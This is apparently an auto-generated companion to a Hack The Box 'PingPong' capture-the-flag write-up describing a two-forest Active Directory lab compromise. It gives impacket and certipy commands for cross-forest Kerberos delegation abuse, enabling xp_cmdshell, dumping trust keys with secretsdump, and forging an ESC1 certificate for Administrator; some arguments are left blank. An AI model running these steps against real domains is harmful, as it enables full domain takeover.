# PingPong

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A4724D4B8DDE50CE`
> Repository: momenbasel/htb-writeups
> Original path: machines/hard/PingPong/README.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/hard/PingPong/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hack The Box
**Difficulty:** hard

## Description

PingPong is an assume-breach, two-forest Active Directory engagement. PING.HTB -> DC1: dc1.ping.htb (external entry point) PONG.HTB -> DC2: dc2.pong.htb (internal-only, reachable via DC1) Bidirectional trust between the forests NTLM is disabled on both domains (Kerberos-only authentication) RC4 is disabled on PONG.HTB (AES256 keys mandatory) Significant host clock skew from real UTC, requiring faketime / ntpdate workarounds on every Kerberos operation Starting from a low-privilege foothold in ping.htb, the path leverages Kerberos and MSSQL delegation to compromise dc2.pong.htb, extracts cross-realm credential material, and returns to ping.htb to abuse AD CS, obtaining a certificate that maps to Administrator@ping.htb.

## Concept

PingPong is an assume-breach, two-forest Active Directory engagement. PING.HTB -> DC1: dc1.ping.htb (external entry point) PONG.HTB -> DC2: dc2.pong.htb (internal-only, reachable via DC1) Bidirectional trust between the forests NTLM is disabled on both domains (Kerberos-only authentication) RC4 is disabled on PONG.HTB (AES256 keys mandatory) Significant host clock skew from real UTC, requiring faketime / ntpdate workarounds on every Kerberos operation Starting from a low-privilege foothold in ping.htb, the path leverages Kerberos and MSSQL delegation to compromise dc2.pong.htb, extracts cross-realm credential material, and returns to ping.htb to abuse AD CS, obtaining a certificate that maps to Administrator@ping.htb.

## Objective

Reproduce the documented solution for PingPong and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 8/8 snippets parsed; none executed.

## Indicators

- Cross-forest trust enumeration (Get-ADTrust, nltest /domain_trusts)
- Kerberos-only authentication (no NTLM fallback)
- AES256 Kerberos keys (RC4 disabled) - ticketer.py / getTGT flags
- Clock skew workaround (ntpdate, faketime) for every Kerberos call
- MSSQL constrained delegation across forest trust
- S4U2Self + S4U2Proxy with cross-realm referrals
- AD CS ESC1/ESC8 template abuse for Administrator@ping.htb certificate mapping
- PKINIT authentication with forged certificate

## Tools

python, impacket, bloodhound, nslookup

## Phases

### lateral_movement: 3. MSSQL Delegation Pivot to PONG.HTB

A service account in ping.htb has constrained delegation to an MSSQL SPN on dc2.pong.htb: The cross-realm referral chain produces a ST for Administrator@PONG.HTB via the trust. Use it:

```bash
impacket-getTGT ping.htb/svc_sql:'' -aesKey 
# S4U2Self + S4U2Proxy across trust:
impacket-getST -spn 'MSSQLSvc/dc2.pong.htb:1433' \
  -impersonate Administrator -dc-ip dc1.ping.htb \
  ping.htb/svc_sql -k -no-pass -aesKey
```

### lateral_movement: 3. MSSQL Delegation Pivot to PONG.HTB (command 2)

A service account in ping.htb has constrained delegation to an MSSQL SPN on dc2.pong.htb: The cross-realm referral chain produces a ST for Administrator@PONG.HTB via the trust. Use it:

```bash
impacket-mssqlclient -k dc2.pong.htb -no-pass
# Inside MSSQL:
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';  -- nt authority\system on DC2 if delegation chains correctly
```

### exfiltration: 4. Extract Cross-Realm Trust Key

From dc2.pong.htb SYSTEM: The trust key allows forging cross-realm referral TGTs back into ping.htb.

```bash
impacket-secretsdump -k -no-pass dc2.pong.htb
# inter-realm trust keys: PONG.HTB  PING.HTB
```

### analysis: 5. AD CS to Administrator@ping.htb

Enumerate certificate templates on ping.htb: ESC1 path: request a cert specifying userPrincipalName = Administrator@ping.htb: PKINIT authentication with the forged cert yields Administrator@PING.HTB:

```bash
certipy find -u @ping.htb -hashes : -dc-ip dc1.ping.htb -vulnerable
# Identify ESC1 / ESC8 template
```

### analysis: 5. AD CS to Administrator@ping.htb (command 2)

Enumerate certificate templates on ping.htb: ESC1 path: request a cert specifying userPrincipalName = Administrator@ping.htb: PKINIT authentication with the forged cert yields Administrator@PING.HTB:

```bash
certipy req -u svc_sql@ping.htb -hashes : \
  -ca PING-CA -template VulnTemplate \
  -upn Administrator@ping.htb -dc-ip dc1.ping.htb
```

### analysis: 5. AD CS to Administrator@ping.htb (command 3)

Enumerate certificate templates on ping.htb: ESC1 path: request a cert specifying userPrincipalName = Administrator@ping.htb: PKINIT authentication with the forged cert yields Administrator@PING.HTB:

```bash
certipy auth -pfx administrator.pfx -dc-ip dc1.ping.htb
# NT hash recovered, PSExec / WMIExec as Administrator
```

## Lessons Learned

- No-NTLM AD is the future. Tooling that assumes NTLM fallback (most Impacket commands without -k) will silently fail. Always pass -k -no-pass -aesKey.
- Cross-forest constrained delegation is undertaught and frequently misconfigured. Trust + delegation is the modern "golden ticket without the golden ticket".
- AD CS ESC1/ESC8 survives despite years of warnings; the forged-UPN trick remains effective when EDITF_ATTRIBUTESUBJECTALTNAME2 or "Supply in request" templates exist.
- Clock skew is the #1 silent killer of Kerberos attack chains. ntpdate or faketime before every getST.
- Multi-forest assume-breach is the closest HTB has come to a real red-team scenario.

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `machines/hard/PingPong/README.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/hard/PingPong/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
